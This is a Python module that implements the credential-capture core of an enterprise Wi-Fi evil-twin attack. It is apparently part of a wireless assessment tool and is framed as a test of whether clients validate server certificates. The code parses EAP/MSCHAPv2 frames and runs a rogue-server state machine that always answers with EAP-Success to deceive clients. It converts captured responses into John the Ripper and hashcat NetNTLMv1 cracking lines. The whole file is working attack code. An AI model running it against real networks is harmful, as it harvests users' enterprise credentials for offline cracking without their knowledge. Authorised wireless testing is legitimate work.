# Copyright (c) 2026, Kara Zajac
# SPDX-License-Identifier: BSD-3-Clause
"""EAP / MSCHAPv2 — the enterprise evil twin's credential engine.

Enterprise Wi-Fi (WPA-Enterprise, 802.1X) authenticates a client against a
server over EAP, not a pre-shared key. The common method, PEAP-MSCHAPv2, sets up
a TLS tunnel — the server presents a certificate — and runs MSCHAPv2 inside it.
An enterprise *evil twin* stands up the target SSID with its own EAP server: a
client that does not validate the server certificate completes MSCHAPv2 against
the twin and leaks a crackable challenge/response (and its identity); a client
that validates the certificate refuses the tunnel and leaks nothing. That is the
test this is built around — **a captured MSCHAPv2 response is itself the finding
that the client did not validate the server certificate.**

This module is the pure engine, the clean-room core `hostapd-wpe` would
otherwise provide: it parses the EAP frames (the identity, and the MSCHAPv2
challenge/response), turns an MSCHAPv2 response into the crackable NetNTLMv1
artifacts (a John `$NETNTLM$` line and a hashcat ``-m 5500`` line, as asleap /
hostapd-wpe do), and collects captures split by trust. The MSCHAPv2 challenge
hash follows RFC 2759 §8 and is checked against that RFC's test vector. No
sockets and no radio: the module (eviltwin.py) stands the server and feeds the
exchange here. Standing the 802.1X/EAP server itself — an authenticator the
image does not carry (hostapd) — is the next increment.
"""
import hashlib

# EAP codes (RFC 3748)
EAP_REQUEST, EAP_RESPONSE, EAP_SUCCESS, EAP_FAILURE = 1, 2, 3, 4
# EAP method types
EAP_IDENTITY = 1
EAP_MSCHAPV2 = 26
# MSCHAPv2 op-codes (RFC draft-kamath-pppext-eap-mschapv2)
MS_CHALLENGE, MS_RESPONSE, MS_SUCCESS, MS_FAILURE = 1, 2, 3, 4


# --- MSCHAPv2 and the crackable artifacts ---------------------------------

def challenge_hash(peer_challenge, auth_challenge, username):
    """RFC 2759 §8.2 ChallengeHash — the 8-byte challenge a NetNTLMv1 cracker
    pairs with the NT response. @username is the bare MSCHAPv2 user name."""
    if isinstance(username, str):
        username = username.encode("latin-1", "replace")
    h = hashlib.sha1()                                   # noqa: S324 (protocol)
    h.update(peer_challenge)
    h.update(auth_challenge)
    h.update(username)
    return h.digest()[:8]


def netntlm_jtr(username, challenge, nt_response):
    """the John the Ripper NETNTLM line (hashcat -m 5500 reads it too):
    ``user:$NETNTLM$<challenge>$<nt-response>``."""
    return f"{username}:$NETNTLM${challenge.hex()}${nt_response.hex()}"


def hashcat_5500(username, challenge, nt_response):
    """the hashcat -m 5500 (NetNTLMv1) line: ``user::::<nt-response>:<challenge>``
    (empty domain and LM fields, as hostapd-wpe emits)."""
    return f"{username}::::{nt_response.hex()}:{challenge.hex()}"


# --- the EAP frame parser (pure) ------------------------------------------

def parse_eap(data):
    """parse one EAP packet, or None if it is not one. Identity yields
    ``{code, id, type, identity}``; MSCHAPv2 yields ``{…, opcode, …}`` with the
    challenge or response fields; a Success/Failure yields ``{code, id, type:
    None}``. Tolerant of truncation — it never raises on a short/garbage frame."""
    if len(data) < 4:
        return None
    code, ident = data[0], data[1]
    if code not in (EAP_REQUEST, EAP_RESPONSE, EAP_SUCCESS, EAP_FAILURE):
        return None
    length = int.from_bytes(data[2:4], "big")
    if length < 4 or length > len(data):
        length = len(data)
    if length < 5:
        return {"code": code, "id": ident, "type": None}    # Success/Failure
    etype = data[4]
    out = {"code": code, "id": ident, "type": etype}
    body = data[5:length]
    if etype == EAP_IDENTITY:
        out["identity"] = body.decode("latin-1", "replace")
    elif etype == EAP_MSCHAPV2:
        out.update(_parse_mschap(body))
    return out


def _parse_mschap(body):
    """the MSCHAPv2 type-data: OpCode, then for a Challenge the 16-byte
    authenticator challenge + name, for a Response the 49-byte value
    (PeerChallenge[16] + Reserved[8] + NT-Response[24] + Flags[1]) + name."""
    if len(body) < 1:
        return {"opcode": None}
    opcode = body[0]
    out = {"opcode": opcode}
    if opcode in (MS_CHALLENGE, MS_RESPONSE) and len(body) >= 5:
        vsize = body[4]
        value = body[5:5 + vsize]
        out["name"] = body[5 + vsize:].decode("latin-1", "replace")
        if opcode == MS_CHALLENGE and len(value) >= 16:
            out["auth_challenge"] = value[:16]
        elif opcode == MS_RESPONSE and len(value) >= 49:
            out["peer_challenge"] = value[:16]
            out["nt_response"] = value[24:48]
            out["flags"] = value[48]
    return out


# --- builders (for the server side and the tests) -------------------------

def build_eap_identity(identity, eap_id=1, code=EAP_RESPONSE):
    body = bytes([EAP_IDENTITY]) + (identity.encode("latin-1", "replace")
                                    if isinstance(identity, str) else identity)
    return bytes([code, eap_id & 0xff]) + (4 + len(body)).to_bytes(2, "big") \
        + body


def build_mschap_challenge(auth_challenge, name="", eap_id=1, ms_id=0):
    name_b = name.encode("latin-1", "replace") if isinstance(name, str) else name
    value = auth_challenge
    ms = (bytes([MS_CHALLENGE, ms_id & 0xff]) +
          (4 + 1 + len(value) + len(name_b)).to_bytes(2, "big") +
          bytes([len(value)]) + value + name_b)
    body = bytes([EAP_MSCHAPV2]) + ms
    return bytes([EAP_REQUEST, eap_id & 0xff]) + \
        (4 + len(body)).to_bytes(2, "big") + body


def build_mschap_response(peer_challenge, nt_response, name, eap_id=1, ms_id=0,
                          flags=0):
    name_b = name.encode("latin-1", "replace") if isinstance(name, str) else name
    value = peer_challenge + b"\x00" * 8 + nt_response + bytes([flags & 0xff])
    ms = (bytes([MS_RESPONSE, ms_id & 0xff]) +
          (4 + 1 + len(value) + len(name_b)).to_bytes(2, "big") +
          bytes([len(value)]) + value + name_b)
    body = bytes([EAP_MSCHAPV2]) + ms
    return bytes([EAP_RESPONSE, eap_id & 0xff]) + \
        (4 + len(body)).to_bytes(2, "big") + body


def build_eap_success(eap_id):
    """an EAP-Success packet (the twin accepts, so the client sees nothing wrong)"""
    return bytes([EAP_SUCCESS, eap_id & 0xff, 0, 4])


def build_eap_failure(eap_id):
    """an EAP-Failure packet"""
    return bytes([EAP_FAILURE, eap_id & 0xff, 0, 4])


# --- the credential collector ---------------------------------------------

class EapCollector:
    """the evil twin's EAP credential collector. Seeded with the server's own
    AuthenticatorChallenge and the SSID, it reads the client's EAP exchange and,
    on an MSCHAPv2 response, records a capture — the identity, the challenge and
    response, and the crackable NetNTLMv1 lines — de-duplicated by content hash.
    A captured response means the client ran MSCHAPv2 against us, i.e. it did
    **not** validate the server certificate (``validated_cert: False``)."""

    def __init__(self, auth_challenge, essid=None):
        self.auth_challenge = auth_challenge
        self.essid = essid
        self.identity = None
        self.captures = []
        self._seen = set()

    def feed(self, eap_bytes):
        """feed one EAP frame; return a capture dict if a credential fell out,
        else None. Learns the outer identity from EAP-Response/Identity."""
        p = parse_eap(eap_bytes)
        if not p or p.get("code") != EAP_RESPONSE:
            return None
        if p.get("type") == EAP_IDENTITY:
            self.identity = p.get("identity") or self.identity
            return None
        if p.get("type") == EAP_MSCHAPV2 and p.get("opcode") == MS_RESPONSE \
                and "nt_response" in p:
            return self._capture(p)
        return None

    def _capture(self, p):
        name = p.get("name") or self.identity or ""
        chal = challenge_hash(p["peer_challenge"], self.auth_challenge, name)
        jtr = netntlm_jtr(name, chal, p["nt_response"])
        digest = hashlib.sha256(jtr.encode()).hexdigest()
        if digest in self._seen:
            return None
        self._seen.add(digest)
        rec = {"username": name, "essid": self.essid,
               "challenge": chal.hex(), "peer_challenge": p["peer_challenge"].hex(),
               "nt_response": p["nt_response"].hex(), "jtr": jtr,
               "hashcat": hashcat_5500(name, chal, p["nt_response"]),
               "hash": digest, "validated_cert": False}
        self.captures.append(rec)
        return rec


# --- the EAP server state machine -----------------------------------------

class EapServer:
    """the **server** side of the EAP-MSCHAPv2 exchange, as a pure state machine —
    the clean-room core of what `hostapd-wpe` drives.

    It runs the exchange a rogue enterprise AP would: send Request/Identity,
    receive the identity, send an MSCHAPv2 Challenge carrying its own
    AuthenticatorChallenge, receive the client's MSCHAPv2 Response, record the
    capture (via `EapCollector`) and **accept** it (EAP-Success — the twin never
    rejects, so a mis-configured client sees nothing wrong). It turns a received
    EAP frame into the next frame to send plus any capture; the transport (EAPOL
    over the rogue AP, which the image's missing authenticator still gates) is the
    module's job. Seeded with the AuthenticatorChallenge: random on a live twin,
    fixed in tests.
    """

    def __init__(self, auth_challenge, essid=None, eap_id=0):
        self.auth_challenge = auth_challenge
        self.essid = essid
        self.collector = EapCollector(auth_challenge, essid)
        self._id = eap_id & 0xff
        self.state = "start"
        self.capture = None

    def start(self):
        """the first frame to send: EAP-Request/Identity"""
        self._id = (self._id + 1) & 0xff
        self.state = "identity"
        return build_eap_identity("", eap_id=self._id, code=EAP_REQUEST)

    def feed(self, eap_bytes):
        """consume a client EAP frame; return ``(reply_or_None, capture_or_None)``.
        A Response/Identity gets the MSCHAPv2 Challenge; an MSCHAPv2 Response is
        recorded and gets EAP-Success."""
        cap = self.collector.feed(eap_bytes)
        if cap is not None:
            self.capture = cap
            self.state = "done"
            return build_eap_success(self._id), cap
        p = parse_eap(eap_bytes)
        if p and p.get("code") == EAP_RESPONSE and p.get("type") == EAP_IDENTITY:
            self._id = (self._id + 1) & 0xff
            self.state = "challenge"
            return (build_mschap_challenge(self.auth_challenge,
                                           name=self.essid or "",
                                           eap_id=self._id), None)
        return None, None
